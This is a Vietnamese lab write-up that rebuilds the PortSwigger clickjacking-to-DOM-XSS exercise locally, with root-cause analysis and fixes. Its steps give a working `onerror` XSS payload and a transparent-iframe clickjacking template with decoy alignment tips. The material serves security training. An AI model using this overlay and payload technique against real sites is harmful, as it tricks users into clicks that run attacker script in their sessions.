# Lab 1 — Exploiting clickjacking vulnerability to trigger DOM-based XSS

## 1. Nguồn gốc và mục tiêu

Lab local này mô phỏng bài [Exploiting clickjacking vulnerability to trigger DOM-based XSS](https://portswigger.net/web-security/clickjacking/lab-exploiting-to-trigger-dom-based-xss) của PortSwigger Web Security Academy.

Mục tiêu là đặt trang `Submit feedback` vào một iframe trong suốt trên Exploit server, đặt một decoy lên đúng vị trí nút thật, rồi khiến click của victim kích hoạt DOM XSS trong iframe.

## 2. Build và khởi động lab

Mở terminal tại thư mục chứa `docker-compose.yml` của topic Clickjacking:

```powershell
docker compose up --build -d
docker compose ps
docker compose down
```

URL local:

```text
Target:         http://localhost:3221/feedback
Exploit server: http://localhost:3223
```

Exploit server local có thao tác **Store**, **View** và **Deliver exploit**. Deliver chỉ mô phỏng bước gửi tới victim; người chơi mở exploit bằng Chrome và bấm decoy trong cùng browser.

## 3. Phân tích source và root cause

Source vulnerable nằm trong [`clickjacking_app.py`](../../clickjacking_app.py), handler `dom_feedback()`.

### Untrusted input và sink

```javascript
const name = new URLSearchParams(window.location.search).get('name') || '';

document.querySelector('#submit-feedback').addEventListener('click', () => {
  result.innerHTML = name;
});
```

`name` đến từ query string do attacker kiểm soát. `innerHTML` là sink nguy hiểm vì trình duyệt parse giá trị thành HTML và có thể chạy event handler.

Trong bản local, `window.print()` gọi callback `/solve` để hiển thị trạng thái solved; bài gốc mở print dialog:

```javascript
window.print = () => {
  fetch('/solve', {method: 'POST'});
};
```

Target cũng không gửi `X-Frame-Options` hoặc CSP `frame-ancestors`, nên có thể bị nhúng trong iframe.

### Data flow

```mermaid
flowchart LR
    A["Attacker controls exploit HTML"] --> B["iframe loads target URL"]
    B --> C["URLSearchParams reads name"]
    C --> D["Victim clicks decoy"]
    D --> E["Real feedback button receives click"]
    E --> F["name reaches innerHTML"]
    F --> G["img onerror calls print()"]
    G --> H["DOM XSS callback and lab solved"]
```

## 4. Reproduce từng bước

### Step 1 — Kiểm tra target có thể được frame

Mở `http://localhost:3221/feedback` và kiểm tra response bằng Burp. Không có:

```http
X-Frame-Options: DENY
Content-Security-Policy: frame-ancestors 'none'
```

Đây là điều kiện cần để attacker đặt trang target trong iframe.

### Step 2 — Xác nhận DOM XSS trước khi clickjacking

Thử trực tiếp:

```text
http://localhost:3221/feedback?name=%3Cimg%20src%3D1%20onerror%3Dprint%28%29%3E
```

Payload chưa chạy ngay khi tải trang vì code chỉ đưa `name` vào `innerHTML` sau khi nút `Submit feedback` được bấm. Bấm nút thật để xác nhận sink.

Mục đích là tách hai điều kiện: dữ liệu URL phải đi tới sink, và phải có một thao tác người dùng để kích hoạt sink.

### Step 3 — Phân tích payload

```html
<img src=1 onerror=print()>
```

1. `<img>` tạo image element.
2. `src=1` làm việc tải ảnh thất bại.
3. Browser phát sinh `error` event.
4. `onerror` gọi `print()` trong context của target.

Event handler được dùng vì một chuỗi JavaScript thông thường bên trong `innerHTML` không tự động được thực thi, trong khi HTML element có event handler sẽ kích hoạt khi sự kiện tương ứng xảy ra.

### Step 4 — Tạo exploit trên Exploit server

Mở `http://localhost:3223`, chọn `DOM XSS clickjacking`. Template local tương đương:

```html
<style>
  iframe {
    position: relative;
    width: 700px;
    height: 500px;
    opacity: 0.1;
    z-index: 2;
  }
  div {
    position: absolute;
    top: 410px;
    left: 80px;
    z-index: 1;
  }
</style>
<div>Test me</div>
<iframe src="http://localhost:3221/feedback?name=%3Cimg%20src%3D1%20onerror%3Dprint%28%29%3E&amp;email=hacker@attacker.test&amp;subject=test&amp;message=test#feedbackResult"></iframe>
```

`iframe` chứa target thật. `<div>` là nội dung decoy. `opacity: 0.1` dùng khi căn chỉnh; sau đó có thể giảm xuống `0.0001`.

### Step 5 — Căn chỉnh vị trí click

Bấm **Store**, mở **View DOM XSS exploit**, rồi đưa chuột lên `Test me`.

- Cursor phải đổi thành hand khi decoy phủ đúng nút `Submit feedback`.
- Nếu chưa đúng, chỉnh `top`, `left`, `width`, `height`.
- Khi căn xong, đổi `Test me` thành `Click me` và giảm opacity.

Clickjacking cần căn pixel vì attacker không gửi request trực tiếp; browser phải chuyển click vật lý của victim tới control trong iframe.

### Step 6 — Deliver và xác nhận

Chọn **Store**, bấm **Deliver DOM XSS exploit**, rồi bấm `Click me`. Data flow lúc này là:

1. Browser click vào decoy.
2. Click rơi vào nút thật trong iframe.
3. `name` được đưa vào `innerHTML`.
4. Image lỗi gọi `onerror=print()`.
5. Callback local gọi `/solve`; banner solved xuất hiện.

## 5. Vì sao cần kết hợp hai lỗi?

DOM XSS riêng lẻ cần người dùng bấm nút thật. Clickjacking riêng lẻ chỉ đánh lừa người dùng bấm một control hợp lệ. Khi kết hợp, iframe che giấu control thật còn DOM XSS biến click đó thành code execution. CSRF token không tự ngăn clickjacking vì browser vẫn thao tác trong một phiên target hợp lệ.

## 6. Hướng dẫn fix

1. Gửi `Content-Security-Policy: frame-ancestors 'none'` hoặc allowlist đáng tin cậy.
2. Dùng `X-Frame-Options: DENY` hoặc `SAMEORIGIN` cho trình duyệt cũ.
3. Dùng `textContent` thay cho `innerHTML` khi chỉ hiển thị text từ URL.
4. Nếu phải render HTML, dùng sanitizer chặt và kiểm thử event-handler/protocol bypass.
5. Không xem CSRF token là biện pháp chống clickjacking; đây là hai threat model khác nhau.

Code tham khảo: [`secure-reference/headers.py`](../../secure-reference/headers.py).

